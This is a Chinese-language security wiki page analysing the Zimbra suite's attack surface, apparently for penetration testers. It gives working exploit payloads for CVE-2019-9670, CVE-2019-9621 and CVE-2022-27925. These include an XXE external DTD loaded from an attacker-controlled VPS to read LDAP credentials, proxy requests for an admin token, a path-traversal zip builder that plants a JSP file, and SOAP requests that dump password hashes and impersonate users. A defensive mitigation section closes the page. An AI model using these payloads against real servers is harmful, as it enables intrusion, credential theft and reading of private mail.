---
title: Zimbra 协同办公套件攻击面系统分析
description: 深度解析 Zimbra 协同办公套件三大核心漏洞利用链：CVE-2019-9670 XXE 读取配置文件、CVE-2019-9621 代理越权获取
  AdminToken、CVE-2022-27925 备份接口任意文件上传 RCE，含 360 Quake 全网资产测绘数据统计分析。
category: program-analysis
tags:
- Zimbra
- CVE-2019-9670
- CVE-2019-9621
- CVE-2022-27925
- XXE
- SSRF
- RCE
- AdminToken
- SOAP API
- LDAP
- 360 Quake
- 资产测绘
- 后渗透
date: 2024-01-15
updated: '2026-11-18'
---

## 概述

Zimbra 是一套开源协同办公套件，提供 WebMail、日历、通信录、Web 文档管理和创作功能，采用 Ajax 技术模仿 CS 桌面应用风格开发。本页面系统梳理 Zimbra 历史高危漏洞的组合利用链、后渗透利用技术及全网资产测绘现状。

## 核心漏洞利用链

### CVE-2019-9670 + CVE-2019-9621 组合利用

#### 漏洞识别

- **检测入口**：`/Autodiscover/Autodiscover.xml` 接口正常访问且非 404 时，疑似存在 CVE-2019-9670
- **Content-Type 要求**：必须设置为 `application/xml` 才能触发 XML 解析

#### CVE-2019-9670：XXE 读取配置文件

**目标文件**：`/opt/zimbra/conf/localconfig.xml` —— 存储 LDAP 密码、MySQL 加密密文等高价值配置

**利用技术要点**：
- 因目标文件为 XML 格式，需使用 CDATA 标签封装读取内容
- XXE 无法内部实体拼接，需部署外部 DTD 到 VPS

**外部 DTD (evil.dtd)**：
```xml
<!ENTITY % file SYSTEM "file:../conf/localconfig.xml">
<!ENTITY % start "<![CDATA[">
<!ENTITY % end "]]>">
<!ENTITY % all "<!ENTITY fileContents '%start;%file;%end;'>">
```

**POC 数据包**：
```xml
<!DOCTYPE Autodiscover [
    <!ENTITY % dtd SYSTEM "http://VPS/evil.dtd">
    %dtd;
    %all;
]>
<Autodiscover xmlns="http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a">
    <Request>
        <EMailAddress>aaaaa</EMailAddress>
        <AcceptableResponseSchema>&fileContents;</AcceptableResponseSchema>
    </Request>
</Autodiscover>
```

**关键提取字段**：`ldap_password` —— 用于后续 SOAP 认证

> **技术关联**：XXE 漏洞原理与进阶利用技巧详见 [[xxe-xml-dtd-fundamentals]]、[[xxe-prevention-java-jaxp]]

#### 获取低权限 Token (User SOAP API)

利用读取到的 `ldap_password` 通过 SOAP 接口认证：

```http
POST /service/soap HTTP/1.1
Content-Type: application/xml

<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">
  <soap:Header>
    <context xmlns="urn:zimbra">
      <userAgent name="ZimbraWebClient - SAF3 (Win)" version="5.0.15_GA_2851.RHEL5_64"/>
    </context>
  </soap:Header>
  <soap:Body>
    <AuthRequest xmlns="urn:zimbraAccount">
      <account by="adminName">zimbra</account>
      <password>{ldap_password}</password>
    </AuthRequest>
  </soap:Body>
</soap:Envelope>
```

**SOAP 协议文档参考**：
- Admin SOAP API：`https://zimbra.example.com/service/wsdl/ZimbraAdminService.wsdl`
- User SOAP API：`https://zimbra.example.com/service/wsdl/ZimbraUserService.wsdl`

#### CVE-2019-9621：代理越权获取高权限 AdminToken

**利用条件**：
- Host 头需包含端口 `7071`（Admin 管理端口）
- Cookie 携带低权限 Token `ZM_ADMIN_AUTH_TOKEN`
- 通过 `/service/proxy` 代理转发至 `https://127.0.0.1:7071/service/admin/soap`

**POC 数据包**：
```http
POST /service/proxy?target=https://127.0.0.1:7071/service/admin/soap HTTP/1.1
Host: target:7071
Cookie: ZM_ADMIN_AUTH_TOKEN={low_priv_token}
Content-Type: application/xml

<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">
  <soap:Header>
    <context xmlns="urn:zimbra">
      <userAgent name="ZimbraWebClient - SAF3 (Win)" version="5.0.15_GA_2851.RHEL5_64"/>
    </context>
  </soap:Header>
  <soap:Body>
    <AuthRequest xmlns="urn:zimbraAdmin">
      <account by="adminName">zimbra</account>
      <password>{ldap_password}</password>
    </AuthRequest>
  </soap:Body>
</soap:Envelope>
```

> **技术关联**：代理/SSRF 类漏洞利用技巧详见 [[ssrf-bypass-techniques]]、[[ssrf-ctf-exploitation-guide]]

#### AdminToken 上传 WebShell

获取高权限 AdminToken 后，调用上传 API 写入 WebShell：

- **默认存储路径**：`/opt/zimbra/jetty/webapps/zimbra/downloads`
- **成功特征**：响应返回 `window.parent._uploadManager.loaded(1,'null');`
- **访问限制**：默认仍需 AdminToken 认证

---

### CVE-2022-27925：备份接口任意文件上传 RCE

#### 漏洞原理

`/service/extension/backup/mboximport` 接口处理压缩包导入时存在路径遍历，可通过 `account-name`、`account-status`、`ow=cmd` 参数控制写入路径。

#### 利用步骤

**1. 构造恶意压缩包**：
```python
import zipfile
import io

JSP_SHELL = '''test'''
zipFileBuf = io.BytesIO()
f = zipfile.ZipFile(zipFileBuf, 'w')
# 目标路径：/opt/zimbra/jetty_base/webapps/zimbraAdmin/test.jsp
f.writestr('../../../../mailboxd/webapps/zimbraAdmin/test.jsp', JSP_SHELL)
f.close()
payload = zipFileBuf.getvalue()
```

**2. 发送上传请求**：
```http
POST /service/extension/backup/mboximport?account-name=admin&account-status=1&ow=cmd HTTP/1.1
Content-Type: application/zip

{payload}
```

**3. 验证成功**：
- 响应状态码 `401`（特征码）
- 访问 `/zimbraAdmin/test.jsp` 返回 `test`

> **技术关联**：文件上传绕过技术体系详见 [[upload-labs-file-upload-bypass-writeup]]、[[cnvd-2021-49104-eoffice-v9-file-upload-rce]]

---

## 后渗透利用技术

### 敏感配置提取

#### LDAP 连接凭据
从 `localconfig.xml` 中提取：
- `ldap_url`：如 `ldap://mail.zimbra.com:389`
- `ldap_password`

#### MySQL 连接凭据
同步提取数据库连接用户名及加密密文，便于后续离线破解或直接连接。

### SOAP Admin API 后渗透操作

所有操作均需高权限 `AdminToken` 认证。

#### GetLDAPEntriesRequest：导出用户密码 Hash
```xml
<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">
  <soap:Header>
    <context xmlns="urn:zimbra">
      <authToken>{AdminToken}</authToken>
    </context>
  </soap:Header>
  <soap:Body>
    <GetLDAPEntriesRequest xmlns="urn:zimbraAdmin">
      <query>cn=*</query>
      <ldapSearchBase>dc=zimbra,dc=com</ldapSearchBase>
    </GetLDAPEntriesRequest>
  </soap:Body>
</soap:Envelope>
```
- **ldapSearchBase 推导**：LDAP URL `ldap://mail.zimbra.com:389` 对应 `dc=zimbra,dc=com`
- **返回值**：用户邮箱及对应密码 Hash

> **技术关联**：LDAP 注入与枚举技术可参考内网渗透相关页面 [[xd-security-internal-network-penetration-notes-day67-68]]

#### GetAllAccountsRequest：枚举所有账号
```xml
<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">
  <soap:Header>
    <context xmlns="urn:zimbra">
      <authToken>{AdminToken}</authToken>
    </context>
  </soap:Header>
  <soap:Body>
    <GetAllAccountsRequest xmlns="urn:zimbraAdmin"/>
  </soap:Body>
</soap:Envelope>
```
- **返回值**：全量用户邮箱及对应 ID
- **后续利用**：配合 `DelegateAuthRequest` 伪造任意用户身份登录，读取邮件、通讯录等敏感数据

---

## Quake 全网资产测绘数据

### 全球分布统计（去重、去蜜罐、去 CDN 后）

| 指标 | 数值 |
|------|------|
| 全球独立 IP 总数 | 87,467 |

**TOP 5 国家分布**：
1. 波兰 — 24,018
2. 美国 — 21,251
3. 巴西 — 13,135
4. 德国 — 11,946
5. 法国 — 11,846

### 中国大陆及港澳台分布

**TOP 5 省市**：
1. 香港 — 4,678
2. 台湾省 — 1,738
3. 北京市 — 755
4. 广东省 — 577
5. 上海市 — 387

> **技术关联**：360 Quake 搜索语法与实战技巧详见 [[360quake-space-mapping-wechat-archive-202011-202304]]、[[quake-search-syntax-usage-tips]]；资产测绘在漏洞影响面评估中的应用详见 [[firmwaretotal-iot-firmware-analysis-platform]]、[[gitlab-version-fingerprinting-static-assets]]

---

## 攻击链总览

```mermaid
graph TD
    A[CVE-2019-9670 XXE] -->|读取 localconfig.xml| B[获取 ldap_password]
    B --> C[SOAP AuthRequest 获取低权限 Token]
    C --> D[CVE-2019-9621 代理越权]
    D -->|Host:7071 + Proxy| E[获取高权限 AdminToken]
    E --> F[上传 WebShell / 后渗透 API 调用]
    G[CVE-2022-27925 备份接口上传] -->|路径遍历写入 JSP| H[无需认证 RCE]
    F --> I[GetLDAPEntriesRequest 导出密码 Hash]
    F --> J[GetAllAccountsRequest 枚举账号]
    F --> K[DelegateAuth 伪造身份读取邮件]
```

---

## 防御与缓解建议

1. **版本升级**：及时更新至官方修复版本（CVE-2019-9670/9621 修复于 8.7.11/8.8.5+；CVE-2022-27925 修复于 9.0.0 Patch 24+）
2. **接口访问控制**：
   - 禁用或限制 `/Autodiscover/Autodiscover.xml` 公网访问
   - 限制 Admin 端口 7071 仅内网/受信 IP 访问
   - 禁用 `/service/proxy` 代理功能或强制认证
3. **配置文件保护**：确保 `localconfig.xml` 文件权限最小化，防止本地读取泄露
4. **上传接口加固**：对 `mboximport` 等备份/导入接口实施严格路径规范化校验
5. **监控与审计**：
   - 监控异常 SOAP 请求（大量 AuthRequest、GetAllAccountsRequest）
   - 审计 AdminToken 使用异常（异地、异时、高频枚举）
   - 部署 WAF 规则拦截 XXE Payload 特征

---

## 相关知识页面交叉引用

- **XXE 漏洞体系**：[[xxe-xml-dtd-fundamentals]]、[[xxe-prevention-java-jaxp]]
- **SSRF/代理漏洞**：[[ssrf-bypass-techniques]]、[[ssrf-ctf-exploitation-guide]]
- **文件上传 RCE**：[[upload-labs-file-upload-bypass-writeup]]、[[cnvd-2021-49104-eoffice-v9-file-upload-rce]]
- **内网渗透/凭证导出**：[[xd-security-internal-network-penetration-notes-day65-66]]、[[xd-security-internal-network-penetration-notes-day67-68]]
- **360 Quake 资产测绘**：[[360quake-space-mapping-wechat-archive-202011-202304]]、[[quake-search-syntax-usage-tips]]
- **C2/后渗透框架**：[[cobalt-strike-external-c2-smb-beacon]]、[[covenant-c2-framework-analysis]]
- **应急响应/WebShell 溯源**：[[security-incident-response-webshell-case-study]]、[[xd-security-incident-response-notes]]

---

## 参考资料

- Zimbra SOAP API 官方文档：`https://files.zimbra.com/docs/soap_api/8.8.15/api-reference/`
- 360 Quake 网络空间测绘平台：`https://quake.360.cn/`
- CVE 官方记录：CVE-2019-9670、CVE-2019-9621、CVE-2022-27925

## 来源

- [360Quake空间测绘-202011-202304_27](../sources/360Quake空间测绘-202011-202304_27.md)
